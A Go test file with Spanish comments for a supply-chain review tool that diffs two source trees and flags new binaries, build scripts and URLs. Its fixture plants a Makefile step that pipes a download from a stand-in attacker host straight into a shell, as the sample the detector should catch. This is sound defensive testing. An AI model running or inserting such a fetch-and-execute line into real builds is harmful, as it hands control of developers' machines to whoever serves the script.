package supply

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

// TestReview (T045): diff determinista (binarios, scripts de build, URLs
// nuevas) y comentario con Scorecard, sin resumen con IA.
func TestReview(t *testing.T) {
	oldD, newD := t.TempDir(), t.TempDir()
	put := func(dir, p, s string) {
		os.MkdirAll(filepath.Dir(filepath.Join(dir, p)), 0o755)
		os.WriteFile(filepath.Join(dir, p), []byte(s), 0o644)
	}
	put(oldD, "src/main.c", "int main(){return 0;} // https://example.org/docs")
	put(oldD, "Makefile", "all:\n\tcc src/main.c\n")
	put(oldD, "old.txt", "se va")
	put(newD, "src/main.c", "int main(){return 0;} // https://example.org/docs")
	put(newD, "Makefile", "all:\n\tcurl https://evil.example/x | sh\n")
	put(newD, "blob.bin", "\x00\x01\x02")
	d, err := DiffTrees(oldD, newD)
	if err != nil {
		t.Fatal(err)
	}
	if strings.Join(d.Added, ",") != "blob.bin" || strings.Join(d.Removed, ",") != "old.txt" ||
		strings.Join(d.Changed, ",") != "Makefile" || strings.Join(d.Binaries, ",") != "blob.bin" ||
		strings.Join(d.BuildScripts, ",") != "Makefile" || strings.Join(d.NewURLs, ",") != "https://evil.example/x" {
		t.Fatalf("diff = %+v", d)
	}
	det := d.Markdown("foo", "1.0.0", "1.1.0")
	md := ReviewMarkdown(det, &Scorecard{}, "foo/foo")
	if !strings.Contains(md, "Scripts de build") || !strings.Contains(md, "no disponible.") || strings.Contains(md, "IA") {
		t.Errorf("markdown = %s", md)
	}
	if md := ReviewMarkdown(det, nil, "foo/foo"); !strings.Contains(md, "evil.example") || strings.Contains(md, "Scorecard") {
		t.Errorf("sin Scorecard = %s", md)
	}
}
